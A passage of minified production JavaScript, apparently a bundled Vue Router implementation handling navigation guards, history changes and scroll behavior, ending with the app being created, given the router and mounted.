        .then((b) => {
          if (b) {
            if (Et(b, 2))
              return He(
                ie($(b.to), { state: re, force: ce, replace: V }),
                R || h,
              );
          } else b = Le(h, P, !0, V, re);
          return pe(h, P, b), b;
        })
    );
  }
  function W(w, R) {
    const E = K(w, R);
    return E ? Promise.reject(E) : Promise.resolve();
  }
  function fe(w, R) {
    let E;
    const [P, re, ce] = Mp(w, R);
    E = Uo(P.reverse(), "beforeRouteLeave", w, R);
    for (const U of P)
      U.leaveGuards.forEach((h) => {
        E.push(St(h, w, R));
      });
    const V = W.bind(null, w, R);
    return (
      E.push(V),
      tr(E)
        .then(() => {
          E = [];
          for (const U of i.list()) E.push(St(U, w, R));
          return E.push(V), tr(E);
        })
        .then(() => {
          E = Uo(re, "beforeRouteUpdate", w, R);
          for (const U of re)
            U.updateGuards.forEach((h) => {
              E.push(St(h, w, R));
            });
          return E.push(V), tr(E);
        })
        .then(() => {
          E = [];
          for (const U of w.matched)
            if (U.beforeEnter && !R.matched.includes(U))
              if (Array.isArray(U.beforeEnter))
                for (const h of U.beforeEnter) E.push(St(h, w, R));
              else E.push(St(U.beforeEnter, w, R));
          return E.push(V), tr(E);
        })
        .then(
          () => (
            w.matched.forEach((U) => (U.enterCallbacks = {})),
            (E = Uo(ce, "beforeRouteEnter", w, R)),
            E.push(V),
            tr(E)
          ),
        )
        .then(() => {
          E = [];
          for (const U of a.list()) E.push(St(U, w, R));
          return E.push(V), tr(E);
        })
        .catch((U) => (Et(U, 8) ? U : Promise.reject(U)))
    );
  }
  function pe(w, R, E) {
    for (const P of l.list()) P(w, R, E);
  }
  function Le(w, R, E, P, re) {
    const ce = K(w, R);
    if (ce) return ce;
    const V = R === kt,
      U = ir ? history.state : {};
    E &&
      (P || V
        ? o.replace(w.fullPath, ie({ scroll: V && U && U.scroll }, re))
        : o.push(w.fullPath, re)),
      (c.value = w),
      Jt(w, R, E, V),
      $e();
  }
  let ke;
  function Qe() {
    ke ||
      (ke = o.listen((w, R, E) => {
        const P = T(w),
          re = Ie(P);
        if (re) {
          He(ie(re, { replace: !0 }), P).catch(Fr);
          return;
        }
        f = P;
        const ce = c.value;
        ir && $9(P1(ce.fullPath, E.delta), Co()),
          fe(P, ce)
            .catch((V) =>
              Et(V, 12)
                ? V
                : Et(V, 2)
                  ? (He(V.to, P)
                      .then((U) => {
                        Et(U, 20) &&
                          !E.delta &&
                          E.type === tn.pop &&
                          o.go(-1, !1);
                      })
                      .catch(Fr),
                    Promise.reject())
                  : (E.delta && o.go(-E.delta, !1), le(V, P, ce)),
            )
            .then((V) => {
              (V = V || Le(P, ce, !1)),
                V &&
                  (E.delta
                    ? o.go(-E.delta, !1)
                    : E.type === tn.pop && Et(V, 20) && o.go(-1, !1)),
                pe(P, ce, V);
            })
            .catch(Fr);
      }));
  }
  let _t = Ir(),
    Yt = Ir(),
    be;
  function le(w, R, E) {
    $e(w);
    const P = Yt.list();
    return (
      P.length ? P.forEach((re) => re(w, R, E)) : console.error(w),
      Promise.reject(w)
    );
  }
  function te() {
    return be && c.value !== kt
      ? Promise.resolve()
      : new Promise((w, R) => {
          _t.add([w, R]);
        });
  }
  function $e(w) {
    return (
      be ||
        ((be = !w),
        Qe(),
        _t.list().forEach(([R, E]) => (w ? E(w) : R())),
        _t.reset()),
      w
    );
  }
  function Jt(w, R, E, P) {
    const { scrollBehavior: re } = e;
    if (!ir || !re) return Promise.resolve();
    const ce =
      (!E && z9(P1(w.fullPath, 0))) ||
      ((P || !E) && history.state && history.state.scroll) ||
      null;
    return ba()
      .then(() => re(w, R, ce))
      .then((V) => V && H9(V))
      .catch((V) => le(V, w, R));
  }
  const mt = (w) => o.go(w);
  let ot;
  const Ke = new Set();
  return {
    currentRoute: c,
    addRoute: x,
    removeRoute: A,
    hasRoute: M,
    getRoutes: j,
    resolve: T,
    options: e,
    push: X,
    replace: ge,
    go: mt,
    back: () => mt(-1),
    forward: () => mt(1),
    beforeEach: i.add,
    beforeResolve: a.add,
    afterEach: l.add,
    onError: Yt.add,
    isReady: te,
    install(w) {
      const R = this;
      w.component("RouterLink", kp),
        w.component("RouterView", Sp),
        (w.config.globalProperties.$router = R),
        Object.defineProperty(w.config.globalProperties, "$route", {
          enumerable: !0,
          get: () => Rr(c),
        }),
        ir &&
          !ot &&
          c.value === kt &&
          ((ot = !0), X(o.location).catch((re) => {}));
      const E = {};
      for (const re in kt) E[re] = ct(() => c.value[re]);
      w.provide(xs, R), w.provide(wc, rn(E)), w.provide(ki, c);
      const P = w.unmount;
      Ke.add(w),
        (w.unmount = function () {
          Ke.delete(w),
            Ke.size < 1 &&
              ((f = kt),
              ke && ke(),
              (ke = null),
              (c.value = kt),
              (ot = !1),
              (be = !1)),
            P();
        });
    },
  };
}
function tr(e) {
  return e.reduce((t, r) => t.then(() => r()), Promise.resolve());
}
function Mp(e, t) {
  const r = [],
    n = [],
    o = [],
    i = Math.max(t.matched.length, e.matched.length);
  for (let a = 0; a < i; a++) {
    const l = t.matched[a];
    l && (e.matched.find((f) => pr(f, l)) ? n.push(l) : r.push(l));
    const c = e.matched[a];
    c && (t.matched.find((f) => pr(f, c)) || o.push(c));
  }
  return [r, n, o];
}
const Sc = o3(x3),
  Np = Tp({ history: K9(), routes: A9 });
Sc.use(Np);
Sc.mount("#app");
